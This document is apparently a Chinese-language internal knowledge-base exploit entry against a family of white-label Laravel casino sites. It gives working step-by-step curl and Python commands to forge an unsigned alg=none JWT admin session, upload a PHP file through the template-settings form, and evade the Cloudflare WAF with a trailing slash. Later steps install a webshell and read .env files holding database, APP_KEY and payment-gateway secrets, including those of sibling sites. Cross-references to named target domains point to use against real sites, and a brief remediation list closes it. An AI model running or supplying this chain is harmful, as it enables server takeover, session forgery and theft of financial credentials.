# 白标 Laravel BackOffice `/backend/settings/template` 任意扩展名上传 → PHP 代码执行

## 1. 漏洞本质
后台「模板设置」页的 logo / icon / favicon 上传分支只做 `move()`，**不校验扩展名、不校验内容类型**，落盘路径与文件名可预测：

```
/uploads/template/{field}_{unixtime}.{原始后缀}
例：/uploads/template/icon_1794202122.php
```

该目录位于站点 public 根下且被 PHP-FPM 接管，因此 `.php` 后缀 = 任意代码执行。
Cloudflare WAF 对 `.php` 直连返回 403（拦截页约 4.5KB），**加尾斜杠即可绕过**：CF 放行，PHP-FPM 仍按 PATH_INFO 把 `x.php` 交给 PHP 执行。

## 2. 前置条件
1. 目标游戏子域可达（Laravel + Cloudflare + PHP-FPM，白标站群同套代码）。
2. 一个管理员级 `laravel_session`。本族平台零凭据可造：
   - `/game-launch/{provider}/{slug}?token=<JWT>` 不校验 JWT 签名；
   - 构造 `alg=none`、`payload={"sub":"1"}`、第三段留空的 JWT，换取 `sub=1` 的会话；
   - 交叉参考：kb `games.razebet7.com-game-launch-provider-slug-的-token-不校`（id=1141）、`bigbangcasino-fake-jwt-admin-session-backend-addbonus-unauth`（id=1143）。
3. 能访问 `/backend/settings/template` 表单（取 CSRF `_token`）。

## 3. 复现步骤

### 3.0 基线（必做，否则 200 无法归因）
```bash
curl -sk -o /dev/null -D - "https://<HOST>/backend" | head -5
# 未认证期望 302/307 -> /login
```

### 3.1 伪造 alg=none JWT 换后台会话
```bash
TOKEN=$(python3 - <<'PY'
import base64, json
def b(d):
    return base64.urlsafe_b64encode(json.dumps(d, separators=(',',':')).encode()).rstrip(b'=').decode()
print(b({"typ":"JWT","alg":"none"}) + "." + b({"sub":"1","iat":1700000000,"exp":2000000000}) + ".")
PY
)
curl -sk -c cj -o /dev/null -D - "https://<HOST>/game-launch/EGT/EGT?token=$TOKEN"
# 期望：HTTP/2 302，Location: /game/EGT/EGT，Set-Cookie: laravel_session=...

curl -sk -b cj -o /dev/null -w '%{http_code} %{size_download}\n' "https://<HOST>/backend"
# 期望：200 64635  <title>Dashboard - <BRAND></title>
```
`sub` 必须是后台用户 id（常见 1）。玩家级 sub 打 `/backend` 会 302 回 `/login`。

### 3.2 取表单字段与 CSRF
```bash
curl -sk -b cj "https://<HOST>/backend/settings/template" -o tpl.html
grep -oE 'name="[^"]*_file"' tpl.html      # template_logo_icon_file / template_logo_file / template_favicon_file
grep -o 'name="_token" value="[^"]*"' tpl.html
```

### 3.3 上传 PHP（后缀原样保留）
```bash
printf '<?php echo "PWN_OK"; ?>' > p.php

curl -sk -b cj -c cj -o /dev/null -D - -X POST \
  "https://<HOST>/backend/settings/template" \
  -F "_token=<TOKEN>" \
  -F "template_site_name=Demo" \
  -F "template_logo_icon_file=@p.php;type=image/png;filename=cache_probe.php"
```
判据：
- HTTP 302 `Location: /backend/settings/template`
- 重新 GET 该页面，HTML 中出现 `src="/uploads/template/icon_<unixtime>.php"`

`type=image/png` 只是为了让前端/中间层放行，服务端未校验；`filename` 的 `.php` 后缀被保留。

### 3.4 触发执行（关键：尾斜杠绕 WAF）
```bash
# 直连会被 Cloudflare WAF 拦
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://<HOST>/uploads/template/icon_<unixtime>.php"
# 期望：403 4548（CF 拦截页）

# 尾斜杠：CF 放行 + PHP-FPM PATH_INFO 解析
curl -sk -w '\n%{http_code} %{size_download}\n' \
  "https://<HOST>/uploads/template/icon_<unixtime>.php/"
# 期望：200 11  PWN_OK
```

### 3.5 升级为交互命令执行
把加密马（如 phpenc）作为 `p.php` 上传，落盘后以 `.../<name>.php/` 结尾的 URL 注册会话，再执行：
```bash
id; uname -a; pwd
# uid=1000(www) gid=1000(www)
# Linux <host>
# /www/wwwroot/<brand>/public/uploads/template
```
说明：执行身份是 web 用户 `www`，非 root；但同机多 vhost 的 `.env` 一般对该用户可读。

### 3.6 凭证收口（路径线索）
```bash
# cwd = /www/wwwroot/<brand>/public/uploads/template
cat /www/wwwroot/<brand>/.env
ls -d /www/wwwroot/*/          # 同机兄弟站点
cat /www/wwwroot/<sibling>/.env
```
本族目标实测该路径下可拿到：
- 主站 `.env`：`APP_KEY`、`JWT_SECRET`、MySQL 帐号口令（`DB_USERNAME` / `DB_PASSWORD`）
- 支付/商城子站 `.env`：支付网关 API Key 与 IPN 签名密钥、PostgreSQL 业务库帐号（`DATABASE_URL`）

拿到 `APP_KEY` 后可在本地重算 Laravel `laravel_session`/加密 Cookie，脱离 webshell 维持后台访问；拿到支付密钥可进入代付/回调面。

> 入库已脱敏：上述 .env 的真实密钥值不记录在本条目内，复现时现场读取。

## 4. 判据速查
| 观察点 | 成立信号 |
|---|---|
| 会话伪造 | `/game-launch` 302 + `laravel_session`；`/backend` 200 且含 Dashboard 标题 |
| 上传可写 | POST 302；表单页回显 `src="/uploads/template/icon_<ts>.php"` |
| 后缀未过滤 | 回显路径后缀就是提交的 `.php`（不是 `.jpg`/随机名） |
| WAF 存在 | 直连 `.php` → 403，响应约 4.5KB |
| 绕过成功 | `.php/` → 200 且输出载荷 |
| 执行身份 | `id` → `uid=1000(www)` |

## 5. 失败常见原因
1. **直连 `.php` 恒 403**：这是 CF WAF，不是文件不存在；必须带尾斜杠。备选 `/x.php//`、`/x.php%2f`（本族只验证了单体尾斜杠）。
2. **`/backend` 302 到 /login**：sub 不是后台用户；枚举 `sub=1..10`，或先用真实管理员 JWT 作 claim 模板。
3. **`_token` 报 419**：Laravel CSRF 一次性，每次 POST 前重新 GET 表单页，并保持同一 cookie jar。
4. **302 但页面 src 未变化**：字段名不对或被过滤，换 `template_logo_file` / `template_favicon_file` 逐个试；也可能该模板分支只接受 png，需配合 `type=image/png` + 文件名后缀。
5. **落盘目录不是 `/uploads/template`**：以页面回显的 `src` 为唯一准绳，不猜路径。
6. **上传成功但访问 404**：unixtime 秒级，可能有并发覆盖；回显里取准确文件名。
7. 执行机若挂系统代理，请求可能被代理接管导致 403/5xx 误判，用 `curl --noproxy '*'` 直连。

## 6. 修复建议（供报告）
- 上传分支白名单扩展名（只允许 png/jpg/ico/svg）+ 服务端 MIME/魔数校验 + 随机重命名（不要用原始后缀）。
- 上传目录禁止脚本执行（nginx `location ^~ /uploads/ { ... }` 不转 PHP-FPM，或 `php_admin_flag engine off`）。
- `/game-launch` 必须验签 JWT，并校验 `sub` 与会话身份的绑定关系。
- CF WAF 不能作为唯一防线：尾斜杠 PATH_INFO 绕过说明规则需覆盖 `/\.php(/|$)` 并配合源站硬隔离。
